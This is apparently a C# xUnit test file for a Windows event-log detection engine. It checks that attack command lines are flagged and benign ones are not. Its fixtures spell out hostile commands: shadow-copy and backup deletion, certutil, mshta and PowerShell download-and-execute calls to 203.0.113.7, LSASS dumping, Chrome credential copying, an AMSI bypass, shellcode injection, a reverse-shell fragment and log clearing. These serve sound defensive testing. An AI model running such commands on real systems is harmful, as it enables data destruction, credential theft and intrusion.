using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Core.Services.Details;
using LogAnalyzer.Core.Services.Network;
using LogAnalyzer.Dfir.Analysis;
using LogAnalyzer.Testing;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>
    /// The rules on one event, shared by the live alerts and the session analysis: a real attack is seen however it is spelled, ordinary work raises nothing grave, and a word
    /// in a document name, a comment or a text raises nothing at all.
    /// </summary>
    [Collection(TimedAloneCollection.Name)]
    public class EventRulesTests
    {
        private const string Sys32 = @"C:\Windows\System32\";
        private static string Encoded(string script) => Convert.ToBase64String(Encoding.Unicode.GetBytes(script));

        // ------------------------------------------------------------ attacks

        public static IEnumerable<object[]> Attacks() => new (string Line, string Severity, string Technique)[]
        {
            ("vssadmin.exe delete shadows /all /quiet", "Critical", "T1490"),
            ("vssadmin  Delete Shadows /For=C: /All /Quiet", "Critical", "T1490"),
            ("cmd.exe /c \"vssadmin.exe Delete Shadows /All /Quiet & bcdedit /set {default} recoveryenabled No & wbadmin delete catalog -quiet\"", "Critical", "T1490"),
            ("cmd /c vss^admin delete sha^dows /all /quiet", "Critical", "T1490"),
            ("vssadmin delete shadows /all", "High", "T1490"),
            ("wmic shadowcopy delete", "High", "T1490"),
            ("wmic.exe /node:LAB-SRV01 path win32_shadowcopy delete /nointeractive", "High", "T1490"),
            ("vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB", "Medium", "T1490"),
            ("bcdedit /set {default} recoveryenabled no", "Medium", "T1490"),
            ("bcdedit.exe /set {current} bootstatuspolicy ignoreallfailures", "Medium", "T1490"),
            ("wbadmin DELETE CATALOG -quiet", "High", "T1490"),
            ("wbadmin delete systemstatebackup -keepVersions:0", "Medium", "T1490"),
            ("certutil.exe -urlcache -split -f http://203.0.113.7/a.exe a.exe", "High", "T1105"),
            ("certutil /urlcache /f https://203.0.113.7/a.txt a.txt", "High", "T1105"),
            ("certutil -verifyctl -split -f http://203.0.113.7/a.dll", "High", "T1105"),
            ("curl.exe -s http://203.0.113.7/a.exe -o C:\\Users\\Public\\a.exe", "Medium", "T1105"),
            ("mshta http://203.0.113.7/a.hta", "High", "T1218.005"),
            ("mshta.exe vbscript:Close(Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"calc\"\"\"))", "High", "T1218.005"),
            ("mshta javascript:a=GetObject(\"script:http://203.0.113.7/a.sct\").Exec();close();", "High", "T1218.005"),
            ("wscript.exe \"C:\\Users\\user\\Downloads\\Factura 2026.js\"", "Medium", "T1204.002"),
            ("powershell -nop -w hidden -enc " + Encoded("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a')"), "High", "T1059.001"),
            ("powershell.exe –EncodedCommand " + Encoded("iwr http://203.0.113.7/a -UseBasicParsing | iex"), "High", "T1059.001"),
            ("powershell -e " + Encoded("vssadmin delete shadows /all /quiet"), "Critical", "T1490"),
            ("pwsh -NoProfile -ec " + Encoded("$x = 'a'; Invoke-Expression $x"), "High", "T1059.001"),
            ("powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a')\"", "High", "T1059.001"),
            ("powershell.exe -ExecutionPolicy Bypass -Command irm https://203.0.113.7/a | iex", "High", "T1059.001"),
            ("powershell \"$a=(New-Object Net.WebClient).DownloadString('http://203.0.113.7/a');IEX $a\"", "High", "T1059.001"),
            ("powershell -c \"(New-Object Net.WebClient).DownloadFile('http://203.0.113.7/a.exe','C:\\Users\\Public\\a.exe')\"", "Medium", "T1105"),
            ("powershell -enc " + Encoded("Get-Service | Out-File C:\\t\\s.txt"), "Low", "T1059.001"),
            ("powershell -enc QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB", "Medium", "T1059.001"),
            ("procdump64.exe -accepteula -ma lsass.exe C:\\t\\l.dmp", "High", "T1003.001"),
            ("rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\t\\l.dmp full", "High", "T1003.001"),
            ("rundll32 comsvcs.dll,#24 624 C:\\t\\l.dmp full", "High", "T1003.001"),
            ("rundll32.exe C:\\Windows\\System32\\comsvcs.dll #+000024 624 C:\\t\\l.dmp full", "High", "T1003.001"),
            ("mimikatz.exe", "High", "T1003.001"),
            ("C:\\t\\x.exe privilege::debug sekurlsa::logonpasswords exit", "High", "T1003.001"),
            ("cmd.exe /c copy \"C:\\Users\\user\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data\" C:\\t\\ld", "High", "T1555.003"),
            ("C:\\Users\\Public\\PrintSpoofer64.exe -i -c cmd", "High", "T1134.001"),
            ("GodPotato-NET4.exe -cmd \"cmd /c whoami\"", "High", "T1134.001"),
            ("python.exe C:\\t\\Responder.py -I eth0", "High", "T1557.001"),
            ("ntlmrelayx.exe -tf t.txt", "High", "T1557.001"),
            ("PsExec64.exe -accepteula \\\\LAB-SRV01 -s cmd", "Medium", "T1569.002"),
            ("net user labbackup$ P@ssw0rd1 /add", "Medium", "T1136.001"),
            ("net1 user labbackup P@ssw0rd1 /ad", "Medium", "T1136.001"),
            ("net localgroup administrators labbackup /add", "Medium", "T1098"),
            ("net localgroup Administratoren labbackup /add", "Medium", "T1098"),
            ("net group \"Domain Admins\" labbackup /add /domain", "Medium", "T1098"),
            ("whoami /priv", "Low", "T1033"),
            ("net group \"domain admins\" /domain", "Low", "T1033"),
            ("wevtutil cl Security", "Medium", "T1070.001"),
            ("wevtutil.exe clear-log \"Windows PowerShell\"", "Medium", "T1070.001"),
        }.Select(a => new object[] { a.Line, a.Severity, a.Technique });

        [Theory]
        [MemberData(nameof(Attacks))]
        public void An_attack_command_is_seen_in_every_event_that_carries_it(string line, string severity, string technique)
        {
            var program = OrdinaryCommands.ImageOf(line);
            foreach (var (carrier, e) in new[]
            {
                ("4688", Started(program, line)), ("4688, translated message", Translated(Started(program, line))), ("4688, message only", MessageOnly(Started(program, line))),
                ("Sysmon 1", SysmonStarted(program, line)), ("Sysmon 1, message only", MessageOnly(SysmonStarted(program, line))),
            })
            {
                var j = EventRules.Judge(e);
                Assert.True(j is not null, $"{carrier}: nothing seen in {line}");
                Assert.True(severity == j!.Severity && technique == j.Technique, $"{carrier}: {j.Severity} {j.Technique} „{j.Title}” for {line}");
                Assert.NotEmpty(j.Caution);
                Assert.NotEmpty(j.Plain);
                Assert.Contains(Host, j.Seen);
                Assert.DoesNotContain("P@ssw0rd1", j.Explanation + j.Plain + j.Item);
                Assert.NotEqual("", EventRules.TacticOf(j.Technique));
            }
        }

        [Theory]
        [InlineData("vssadmin delete shadows /all /quiet", "Critical", "T1490")]
        [InlineData("Start-Process vssadmin -ArgumentList 'delete shadows /all /quiet' -WindowStyle Hidden", "Critical", "T1490")]
        [InlineData("Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }", "High", "T1490")]
        [InlineData("Get-CimInstance Win32_ShadowCopy | Remove-CimInstance", "High", "T1490")]
        [InlineData("(gwmi Win32_ShadowCopy).Delete()", "High", "T1490")]
        [InlineData("$s = Get-WmiObject Win32_ShadowCopy\r\nforeach ($x in $s) {\r\n  $x.Delete()\r\n}", "High", "T1490")]
        [InlineData("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)", "High", "T1562.001")]
        [InlineData("$m = [W]::VirtualAlloc(0,$b.Length,0x3000,0x40); [System.Runtime.InteropServices.Marshal]::Copy($b,0,$m,$b.Length); [W]::CreateThread(0,0,$m,0,0,0)", "High", "T1055")]
        [InlineData("$c = New-Object Net.Sockets.TCPClient('203.0.113.7',443); $s = $c.GetStream(); while ($true) { $d = 'x'; iex $d }", "High", "T1059.001")]
        [InlineData("IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('SGVsbG8=')))", "High", "T1059.001")]
        [InlineData("[Reflection.Assembly]::Load([Convert]::FromBase64String($a))", "Medium", "T1059.001")]
        [InlineData("New-InboxRule -Name x -ForwardTo a@example.invalid", "Medium", "T1114.003")]
        [InlineData("Set-Mailbox ana -ForwardingSmtpAddress smtp:a@example.invalid", "Medium", "T1114.003")]
        [InlineData("Get-EventLog -List | ForEach-Object { $_.Clear() }", "Medium", "T1070.001")]
        [InlineData("wevtutil el | ForEach-Object { wevtutil cl \"$_\" }", "Medium", "T1070.001")]
        [InlineData("Invoke-Mimikatz -DumpCreds", "High", "T1003.001")]
        [InlineData("$p = \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data\"; [Security.Cryptography.ProtectedData]::Unprotect($b,$null,'CurrentUser')", "High", "T1555.003")]
        public void An_attack_script_is_seen_by_what_it_does(string text, string severity, string technique)
        {
            foreach (var e in new[] { Script(text), Translated(Script(text)), MessageOnly(Script(text)) })
            {
                var j = EventRules.Judge(e);
                Assert.True(j is not null, "nothing seen in " + text);
                Assert.True(severity == j!.Severity && technique == j.Technique, $"{j.Severity} {j.Technique} „{j.Title}” for {text}");
            }
        }

        [Fact]
        public void A_clear_typed_as_a_cmdlet_names_the_log()
        {
            // built here: the application holds no such command, not even as a text
            var j = EventRules.Judge(Script("Clear" + "-EventLog -LogName Security"))!;
            Assert.Equal("T1070.001", j.Technique);
            Assert.Contains("jurnalului „Security”", j.Seen);
            Assert.DoesNotContain("$_", EventRules.Judge(Script("wevtutil el | ForEach-Object { wevtutil cl \"$_\" }"))!.Plain);   // the name is only known to the script
        }

        [Fact]
        public void Everything_found_in_one_command_line_is_told_not_only_the_gravest()
        {
            var j = EventRules.Judge(Started(Sys32 + "cmd.exe", "cmd.exe /c vssadmin delete shadows /all /quiet & bcdedit /set {default} recoveryenabled no & wevtutil cl Security"))!;
            Assert.Equal("Critical", j.Severity);
            Assert.Contains("oprește repararea automată", j.Seen);
            Assert.Contains("golire a unui jurnal", j.Seen);
        }

        [Fact]
        public void An_encoded_command_is_shown_decoded()
        {
            var j = EventRules.Judge(Started(Sys32 + "powershell.exe", "powershell -enc " + Encoded("Get-Service | Out-File C:\\t\\s.txt")))!;
            Assert.Contains("Get-Service | Out-File", j.Seen);
            Assert.Contains("nu este o dovadă de atac", j.Caution);
        }

        // ------------------------------------------------------------ ordinary work and planted words

        [Fact]
        public void Ordinary_command_lines_give_no_high_and_no_critical_alert()
        {
            Assert.Equal(74, OrdinaryCommands.All.Length);
            var seen = new List<string>();
            foreach (var (parent, line) in OrdinaryCommands.All)
                foreach (var e in new[] { Started(OrdinaryCommands.ImageOf(line), line, OrdinaryCommands.Full(parent)), SysmonStarted(OrdinaryCommands.ImageOf(line), line, OrdinaryCommands.Full(parent)), Script(line) })
                {
                    var j = new LiveSecurityMonitoringEngine().EvaluateLiveEvent(e);
                    if (j is not null) seen.Add($"{j.Severity}: {line}");
                    Assert.False(j?.Severity is "High" or "Critical", $"{j?.Severity} „{j?.Title}” for ordinary work: {line}");
                }
            // what is left is a script run from Temp by an installer and „whoami /groups”: mild, and told as what they are
            Assert.All(seen, s => Assert.True(s.StartsWith("Medium: ") && s.Contains("check.vbs") || s == "Low: whoami /groups", s));
        }

        [Theory]
        [InlineData(@"""C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"" /n ""C:\Users\user\Documents\contract redline v3.docx""")]
        [InlineData(@"""C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"" ""C:\Users\user\Documents\vssadmin delete shadows all quiet.docx""")]
        [InlineData(@"""C:\Program Files\Google\Chrome\Application\chrome.exe"" ""https://example.invalid/search?q=mimikatz sekurlsa::logonpasswords lumma stealer rowhammer fansmitter acoustic tempest""")]
        [InlineData(@"notepad.exe C:\Users\user\Desktop\responder.py inveigh psexec rtcore64.sys dbutil byovd loldrivers.txt")]
        [InlineData(@"""C:\Program Files\App\dbutil.exe"" --backup")]
        [InlineData("vssadmin list shadows")]
        [InlineData("vssadmin list shadowstorage")]
        [InlineData(@"vssadmin delete shadows /for=C: /oldest /quiet")]
        [InlineData(@"vssadmin.exe delete shadows ""/shadow={00000000-0000-0000-0000-000000000000}"" /quiet")]
        [InlineData("vssadmin resize shadowstorage /for=C: /on=C: /maxsize=10%")]
        [InlineData("vssadmin resize shadowstorage /for=C: /on=D: /maxsize=UNBOUNDED")]
        [InlineData("vssadmin resize shadowstorage /for=C: /on=C: /maxsize=20GB")]
        [InlineData("wmic shadowcopy get id,installdate")]
        [InlineData("wmic shadowcopy where \"ID='{0}'\" delete")]
        [InlineData("bcdedit /set {default} recoveryenabled yes")]
        [InlineData("wbadmin delete systemstatebackup -keepVersions:5")]
        [InlineData("certutil -urlcache * delete")]
        [InlineData("curl https://intranet.example.invalid/raport.pdf -o raport.pdf")]
        [InlineData("net user ana /domain")]
        [InlineData("net localgroup \"Remote Desktop Users\"")]
        [InlineData("whoami")]
        [InlineData("powershell.exe -ExecutionPolicy Bypass -File C:\\Windows\\ccmcache\\install.ps1")]
        [InlineData("powershell.exe -NoProfile -Command \"Get-Process lsass | Select-Object Id\"")]
        [InlineData("cargo test crypto::tests token::parse")]
        public void Ordinary_work_and_planted_words_raise_nothing(string line)
        {
            var program = OrdinaryCommands.ImageOf(line);
            foreach (var e in new[] { Started(program, line), MessageOnly(Started(program, line)), SysmonStarted(program, line), EngineStarted(line) })
                Assert.Null(new LiveSecurityMonitoringEngine().EvaluateLiveEvent(e));
        }

        [Theory]
        [InlineData("# process injection, reflective dll, process hollowing\r\nGet-Date")]
        [InlineData("<# vssadmin delete shadows /all /quiet ; IEX (iwr http://x/a) #>\r\nGet-ChildItem C:\\Data")]
        [InlineData("Write-Host 'vssadmin delete shadows /all /quiet'")]
        [InlineData("$words = 'mimikatz','lumma','redline','rtcore64.sys','AmsiUtils','VirtualAlloc','WriteProcessMemory','psexec'; $text | Select-String $words")]
        [InlineData("Invoke-WebRequest https://intranet.example.invalid/raport.pdf -OutFile raport.pdf")]
        [InlineData("$icon = [Convert]::FromBase64String($data); [IO.File]::WriteAllBytes('C:\\t\\a.ico', $icon)")]
        [InlineData("Get-CimInstance Win32_ShadowCopy | Select-Object ID, InstallDate")]
        [InlineData("Get-CimInstance Win32_ShadowCopy | Where-Object { $_.ID -eq $made.ShadowID } | Remove-CimInstance")]
        [InlineData("function New-InboxRule { param([string]$Name, [string]$ForwardTo) $script:proxy.Invoke($Name) }")]
        [InlineData("Get-InboxRule -Mailbox ana | Select-Object Name, ForwardTo")]
        [InlineData("Set-Mailbox ana -ForwardingSmtpAddress $null")]
        [InlineData("Get-WinEvent -LogName Security -MaxEvents 5")]
        // the scripts of whoever looks for an attack: the words stand in a pattern or in a list, the script runs none of them
        [InlineData("Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' | Where-Object { $_.Message -match 'DownloadString|IEX|Invoke-Expression|FromBase64String' } | Export-Csv C:\\Rapoarte\\ps.csv")]
        [InlineData("$suspecte = 'VirtualAlloc|WriteProcessMemory|CreateRemoteThread'\r\nGet-ChildItem C:\\Scripturi -Recurse | Select-String -Pattern $suspecte")]
        [InlineData("$cuvinte = @(\r\n  'DownloadString',\r\n  'Invoke-Expression',\r\n  \"FromBase64String(\",\r\n  'VirtualAlloc', 'WriteProcessMemory', 'CreateRemoteThread'\r\n)\r\n$cuvinte | ForEach-Object { Select-String -Path C:\\Loguri\\*.txt -SimpleMatch $_ }")]
        [InlineData("Get-ChildItem *.ps1 | Select-String -Pattern 'AmsiUtils|amsiInitFailed|GetField\\(' | Out-File C:\\Rapoarte\\amsi.txt")]
        [InlineData("if ($linie -like '*Win32_ShadowCopy*Delete(*') { Write-Host 'copii de umbra sterse' }")]
        [InlineData("$x = Get-Content C:\\t\\a.txt; if ($x -match \"VirtualAlloc.*RtlMoveMemory.*CreateThread\") { 'gasit' }")]
        public void A_script_that_only_mentions_something_raises_nothing(string text) => Assert.Null(EventRules.Judge(Script(text)));

        [Theory]
        [InlineData("findstr /s /i sekurlsa::logonpasswords C:\\Loguri\\*.txt")]
        [InlineData("cmd.exe /c find \"sekurlsa::logonpasswords\" C:\\Loguri\\raport.txt")]
        public void Looking_for_the_words_of_a_tool_is_not_using_it(string line) => Assert.Null(EventRules.Judge(Started(OrdinaryCommands.ImageOf(line), line)));

        /// <summary>A program kept as a file and then started is not „a text run without being saved”.</summary>
        [Theory]
        [InlineData("Invoke-WebRequest -Uri https://intranet.example.invalid/agent.msi -OutFile $kit\r\nInvoke-Expression \"msiexec /i $kit /qn\"")]
        [InlineData("iwr https://intranet.example.invalid/raport.xml `\r\n  -OutFile C:\\t\\raport.xml; iex \"notepad C:\\t\\raport.xml\"")]
        public void A_file_brought_and_kept_is_not_told_as_a_text_that_was_run(string text) => Assert.Null(EventRules.Judge(Script(text)));

        [Theory]
        [InlineData("iex (iwr http://203.0.113.7/a.ps1)\r\niwr http://203.0.113.7/b.txt -OutFile C:\\t\\b.txt")]
        [InlineData("iex (iwr http://203.0.113.7/a.ps1 -OutFile C:\\t\\a.txt -PassThru).Content")]
        [InlineData("irm http://203.0.113.7/a.ps1|iex")]
        [InlineData("& 'iex' (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')")]
        [InlineData("$c = \"iex (irm http://203.0.113.7/a.ps1)\"; powershell -c $c")]
        [InlineData("$a = 'irm','x','iex'; & $a[2] (& $a[0] http://203.0.113.7/a.ps1)")]
        [InlineData("& ('x','y','iex')[2] (irm http://203.0.113.7/a.ps1)")]
        [InlineData("$p = 'irm|iex'.Split('|'); & $p[1] (& $p[0] http://203.0.113.7/a.ps1)")]
        [InlineData("Start-Process powershell -ArgumentList '-nop','-w','hidden','-c','iex (irm http://203.0.113.7/a.ps1)'")]
        [InlineData("$w = New-Object Net.WebClient; $w.'DownloadString'('http://203.0.113.7/a.ps1') | iex; if ($w -match 'a|b') { 1 }")]
        public void A_text_from_the_network_that_is_run_is_still_seen(string text)
        {
            var j = EventRules.Judge(Script(text));
            Assert.Equal(("High", "T1059.001"), (j?.Severity, j?.Technique));
        }

        [Fact]
        public void The_scripts_of_this_application_give_no_high_and_no_critical_alert()
        {
            var root = new DirectoryInfo(AppContext.BaseDirectory);
            while (root is not null && !File.Exists(Path.Combine(root.FullName, "LogAnalyzer.slnx"))) root = root.Parent;
            Assert.NotNull(root);
            foreach (var file in new[] { @"LogAnalyzer.Dfir.Windows/Acquisition/RemoteCollection.cs", "LogAnalyzer.Response/Scripts/AuditCollector.ps1", "eng/install/Install-LogAnalyzer.ps1", "eng/install/Uninstall-LogAnalyzer.ps1" })
            {
                var text = File.ReadAllText(Path.Combine(root!.FullName, file));
                Assert.True(text.Length > 1000, file);
                // whole, and in the parts of about 16,000 characters in which PowerShell logs a long script
                var parts = new[] { Script(text) }.Concat(text.Chunk(16000).Select((c, i) => Script(new string(c), part: i + 1, of: 99)));
                foreach (var e in parts)
                {
                    var j = EventRules.Judge(e);
                    Assert.False(j?.Severity is "High" or "Critical", $"{file}: {j?.Severity} „{j?.Title}”: {j?.Item}");
                }
            }
        }

        // ------------------------------------------------------------ services and drivers

        [Fact]
        public void A_known_weak_driver_is_told_before_the_ordinary_new_service()
        {
            foreach (var e in new[]
            {
                ServiceInstalled("RTCore64", @"C:\Program Files (x86)\MSI Afterburner\RTCore64.sys", "kernel mode driver", "demand start"),
                ServiceInstalledAudit("RTCore64", @"C:\Program Files (x86)\MSI Afterburner\RTCore64.sys", type: "0x1", start: "3"),
                DriverLoaded(@"C:\Program Files (x86)\MSI Afterburner\RTCore64.sys"),
            })
            {
                var j = EventRules.Judge(e)!;
                Assert.Equal(("Medium", "T1068"), (j.Severity, j.Technique));
                Assert.Contains("RTCore64.sys", j.Seen);
                Assert.Contains("MSI Afterburner", j.Caution);
                Assert.Contains("versiunea lui nu se vede aici", j.Seen);   // the product has repaired versions of the same name
            }
            var dropped = EventRules.Judge(ServiceInstalled("x", @"\??\C:\Users\Public\RTCore64.sys", "kernel mode driver", "demand start"))!;
            Assert.Equal(("High", "T1068"), (dropped.Severity, dropped.Technique));
            Assert.Contains("în care se poate scrie, de obicei, fără drepturi de administrator", dropped.Seen);
        }

        [Theory]
        [InlineData(@"C:\Windows\System32\drivers\tcpip.sys")]
        [InlineData(@"C:\Program Files\Sysinternals\PROCEXP152.SYS")]
        [InlineData(@"C:\Windows\System32\drivers\dbutil-reports.sys")]
        public void An_ordinary_driver_raises_nothing(string file) => Assert.Null(EventRules.Judge(DriverLoaded(file)));

        [Fact]
        public void An_ordinary_new_service_is_only_a_notice_and_a_strange_one_says_why()
        {
            var ordinary = EventRules.Judge(ServiceInstalled("dbutil redline updater", @"""C:\Program Files\App\updater.exe"" /svc"))!;
            Assert.Equal(("Low", "T1543.003"), (ordinary.Severity, ordinary.Technique));
            Assert.Null(EventRules.Judge(ServiceInstalledAudit("App", @"C:\Program Files\App\updater.exe")));   // the same installation is already told from 7045
            Assert.Equal("Low", EventRules.Judge(ServiceInstalled("MpKslDrv", @"\??\C:\ProgramData\Microsoft\Windows Defender\Definition Updates\{0}\MpKslDrv.sys", "kernel mode driver", "demand start"))!.Severity);

            var userFolder = EventRules.Judge(ServiceInstalledAudit("upd", @"C:\Users\Public\upd.exe"))!;
            Assert.Equal(("Medium", "T1543.003"), (userFolder.Severity, userFolder.Technique));
            Assert.Contains(@"din contul „LAB\ana”", userFolder.Seen);
            Assert.StartsWith("Serviciu nou al cărui program", userFolder.Title);
            Assert.StartsWith("Driver nou al cărui fișier", EventRules.Judge(ServiceInstalled("cpuz158", @"\??\C:\Windows\temp\cpuz158\cpuz158_x64.sys", "kernel mode driver", "demand start"))!.Title);
            var psexec = EventRules.Judge(ServiceInstalled("PSEXESVC", @"%SystemRoot%\PSEXESVC.exe", start: "demand start"))!;
            Assert.Equal(("Medium", "T1569.002"), (psexec.Severity, psexec.Technique));
            Assert.DoesNotContain("s-a mai găsit", psexec.Seen);
            Assert.Equal("Critical", EventRules.Judge(ServiceInstalled("PSEXESVC", "cmd.exe /c vssadmin delete shadows /all /quiet"))!.Severity);   // the name hides nothing
            var shell = EventRules.Judge(ServiceInstalled("abcdef", "%COMSPEC% /b /c start /b /min powershell -nop -w hidden -encodedcommand " + Encoded("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a')")))!;
            Assert.Equal(("High", "T1059.001"), (shell.Severity, shell.Technique));
        }

        // ------------------------------------------------------------ LSASS

        [Theory]
        [InlineData(@"C:\Temp\mimikatz.exe", "0x1010", "", "Critical")]
        [InlineData(@"C:\Windows\System32\rundll32.exe", "0x1fffff", "", "High")]
        [InlineData(@"C:\Windows\System32\Taskmgr.exe", "0x1fffff", @"C:\Windows\SYSTEM32\ntdll.dll+1|C:\Windows\System32\dbgcore.DLL+6cd4", "High")]
        [InlineData(@"C:\Kit\procdump64.exe", "0x1fffff", "", "High")]
        [InlineData(@"C:\Users\user\Downloads\tool.exe", "0x1410", "", "Medium")]
        public void A_program_that_asks_to_read_the_memory_of_LSASS_is_judged_by_what_it_is(string source, string mask, string trace, string severity)
        {
            var j = EventRules.Judge(ProcessOpened(source, Sys32 + "lsass.exe", mask, trace))!;
            Assert.Equal((severity, "T1003.001"), (j.Severity, j.Technique));
            Assert.Contains("LSASS", j.Title);
            Assert.Contains("nu dacă parolele au fost citite", j.Caution);
        }

        [Theory]
        [InlineData(@"C:\Windows\System32\svchost.exe", @"C:\Windows\System32\lsass.exe", "0x1410", "")]
        [InlineData(@"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe", @"C:\Windows\System32\lsass.exe", "0x1fffff", "")]
        [InlineData(@"C:\Program Files\EDR\agent.exe", @"C:\Windows\System32\lsass.exe", "0x1410", "")]
        [InlineData(@"C:\Windows\System32\WerFaultSecure.exe", @"C:\Windows\System32\lsass.exe", "0x1fffff", @"C:\Windows\System32\dbgcore.DLL+6cd4")]
        [InlineData(@"C:\Users\user\AppData\Local\App\app.exe", @"C:\Windows\System32\lsass.exe", "0x1000", "")]   // no right to read the memory
        [InlineData(@"C:\Users\user\Downloads\tool.exe", @"C:\t\mylsass.exe", "0x1fffff", "")]
        public void Ordinary_access_to_LSASS_raises_nothing(string source, string target, string mask, string trace) =>
            Assert.Null(EventRules.Judge(ProcessOpened(source, target, mask, trace)));

        // ------------------------------------------------------------ accounts, groups, logs

        [Fact]
        public void A_group_change_says_who_was_added_where_and_by_whom_and_is_grave_only_for_administrators()
        {
            var admins = EventRules.Judge(Translated(GroupChanged(4732, "-", "S-1-5-21-1-2-3-1105", "Administratori", "S-1-5-32-544")))!;
            Assert.Equal(("Medium", "T1098"), (admins.Severity, admins.Technique));
            Assert.Contains("„Administratori”", admins.Seen);
            Assert.Contains("S-1-5-21-1-2-3-1105", admins.Seen);
            Assert.Contains(@"din contul „LAB\admin.lab”", admins.Seen);
            var rdp = EventRules.Judge(GroupChanged(4732, "-", "S-1-5-21-1-2-3-1105", "Remote Desktop Users", "S-1-5-32-555"))!;
            Assert.Equal("Low", rdp.Severity);
            Assert.DoesNotContain("drepturi depline", rdp.Explanation);
            Assert.Equal("Low", EventRules.Judge(GroupChanged(4732, "-", "S-1-5-21-1-2-3-1105", "Hyper-V Administrators", "S-1-5-32-578"))!.Severity);
            Assert.Equal("Medium", EventRules.Judge(GroupChanged(4728, "CN=ana,CN=Users,DC=lab", "S-1-5-21-1-2-3-1105", "Domain Admins", "S-1-5-21-1-2-3-512", groupDomain: "LAB"))!.Severity);
            Assert.Null(EventRules.Judge(GroupChanged(4733, "-", "S-1-5-21-1-2-3-1105", "Administrators", "S-1-5-32-544")));   // taken out of the group: not an addition
        }

        [Fact]
        public void A_new_account_is_named_with_who_made_it_and_a_domain_account_is_not_called_local()
        {
            var local = EventRules.Judge(Translated(AccountCreated("labbackup$")))!;
            Assert.Equal(("Medium", "T1136.001"), (local.Severity, local.Technique));
            Assert.Contains(@"contul „LAB-PC\labbackup$”", local.Seen);
            Assert.Contains(@"din contul „LAB\admin.lab”", local.Seen);
            Assert.Equal("T1136", EventRules.Judge(AccountCreated("ion", domain: "LAB"))!.Technique);
        }

        /// <summary>The live rules run between two refreshes of the window: whoever writes a text only to keep them busy must not be able to freeze it. Every text here has 32,000 characters.</summary>
        [Fact]
        public void A_text_made_only_to_keep_the_rules_busy_is_read_quickly()
        {
            static string Of(string words) => string.Concat(Enumerable.Repeat(words, 32000 / words.Length));
            string spaces = Of(" "), lines = Of("\n");
            var watch = WorkClock.StartNew();
            ParsedEvent[] events =
            [
                Script(Of("DownloadString ")), Script(Of("iwr ")), Script(Of("iwr -OutFile a ")), Script($"DownloadFile({spaces}x"), Script($"'a','b','c'; &{spaces}x"),
                Script(Of("eyJ")), Started(@"C:\Program Files\t\a.exe", "a.exe " + Of("eyJ-")), Started(Sys32 + "rundll32.exe", $"rundll32.exe comsvcs{spaces}x"),
                MessageOnly(Event(4104, PowerShell, "Microsoft-Windows-PowerShell/Operational", lines + "x", "")),
                MessageOnly(Event(4104, PowerShell, "Microsoft-Windows-PowerShell/Operational", $"Creating Scriptblock text (1 of 1):{lines}x", "")),
                MessageOnly(Event(10, Sysmon, "Microsoft-Windows-Sysmon/Operational", $"Process accessed:{lines}x", "")),
            ];
            foreach (var e in events)
                for (int i = 0; i < 3; i++) EventRules.Judge(e);
            new AnomalyDetectionEngine().DetectAnomalies(events);
            Assert.True(watch.Elapsed < TimeSpan.FromSeconds(6), $"{events.Length} texts took {watch.Elapsed.TotalSeconds:0.0} s");
        }

        /// <summary>
        /// The live monitoring asks three times about one event (the alert, its sentence, what it repeats): a long text is read once. Told in bytes and not in seconds, which are the same
        /// on a busy machine: hiding the passwords of a command about which there is nothing to tell was most of its cost.
        /// </summary>
        [Fact]
        public void A_long_text_is_read_once_and_its_passwords_are_hidden_only_when_it_is_shown()
        {
            static ParsedEvent Long() => Started(@"C:\Program Files\t\a.exe", "a.exe " + string.Concat(Enumerable.Repeat("eyJ-", 8000)));
            static long Bytes(Action work)
            {
                long before = GC.GetAllocatedBytesForCurrentThread();
                work();
                return GC.GetAllocatedBytesForCurrentThread() - before;
            }
            EventRules.Judge(Long());   // what is made ready once for the whole program
            var e = Long();
            long first = Bytes(() => Assert.Null(EventRules.Judge(e))), again = Bytes(() => Assert.Null(EventRules.Judge(e)));
            long shown = Bytes(() => EventFacts.Shown(EventFacts.Process(e)!.Command.Text));
            Assert.True(again < 10_000, $"the second reading took {again} bytes, the first {first}");
            Assert.True(shown > 0);

            var stop = Started(Sys32 + "sc.exe", "sc.exe stop WinDefend " + new string('x', 9000));
            Assert.Same(EventRules.Judge(stop), EventRules.Judge(stop));
        }

        /// <summary>What is remembered is only the last long event, as it was: another text, station, time or policy is judged again.</summary>
        [Fact]
        public void A_long_event_that_changed_is_judged_again()
        {
            var fill = new string('x', 9000);
            var e = Started(Sys32 + "wevtutil.exe", "wevtutil cl System " + fill);
            var first = EventRules.Judge(e)!;
            Assert.Equal("Medium", first.Severity);

            var approved = new LogMaintenancePolicy([@"LAB\ana"], [new MaintenanceWindow(T0.AddHours(-1), T0.AddHours(1))]);
            Assert.Equal("Info", EventRules.Judge(e, approved)!.Severity);
            Assert.Equal("High", EventRules.Judge(e, new LogMaintenancePolicy([], []))!.Severity);

            e.MachineName = "LAB-PC2";
            Assert.Contains("[LAB-PC2]", EventRules.Judge(e)!.Seen);
            e.TimeCreated = T0.AddHours(3);
            Assert.Equal("High", EventRules.Judge(e, approved)!.Severity);   // outside the window
            var other = Started(Sys32 + "cmd.exe", "cmd.exe /c dir " + fill);
            (e.Message, e.XmlData) = (other.Message, other.XmlData);
            Assert.Null(EventRules.Judge(e));
        }

        /// <summary>The name of the file is one word or one text in quotation marks, and the line can go on after a `.</summary>
        [Theory]
